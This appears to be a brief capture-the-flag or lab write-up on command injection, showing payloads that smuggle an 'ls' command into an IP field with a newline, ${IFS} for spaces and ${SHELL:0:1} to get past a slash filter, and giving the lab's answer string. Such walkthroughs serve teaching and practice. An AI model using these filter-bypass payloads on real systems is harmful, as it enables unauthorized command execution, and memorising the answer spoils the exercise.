---
order: 7
---

we have just one question

![[Pasted image 20261208153200.png]]

First, we'll try this payload <span style="color: red; font-weight:bold;">127.0.0.1%0als${IFS}-al${IFS}/home</span> but we got 

![[Pasted image 20261208154207.png]]

ok, we have a problem with <span style="color: red; font-weight:bold;">/</span> so we can substitute it with any env variable uses this char
like <span style="color: red; font-weight:bold;">SHELL</span> if we use in bash
```bash
echo ${SHELL:0:1}
```

![[Pasted image 20261208154605.png]]

so, we can use this payload <span style="color: red; font-weight:bold;">127.0.0.1%0als${IFS}-al${IFS}${SHELL:0:1}home</span> and we got this output

![[Pasted image 20261208155000.png]]


ok, the answer is <span style="color:yellow; font-size:20px;">1nj3c70r</span>
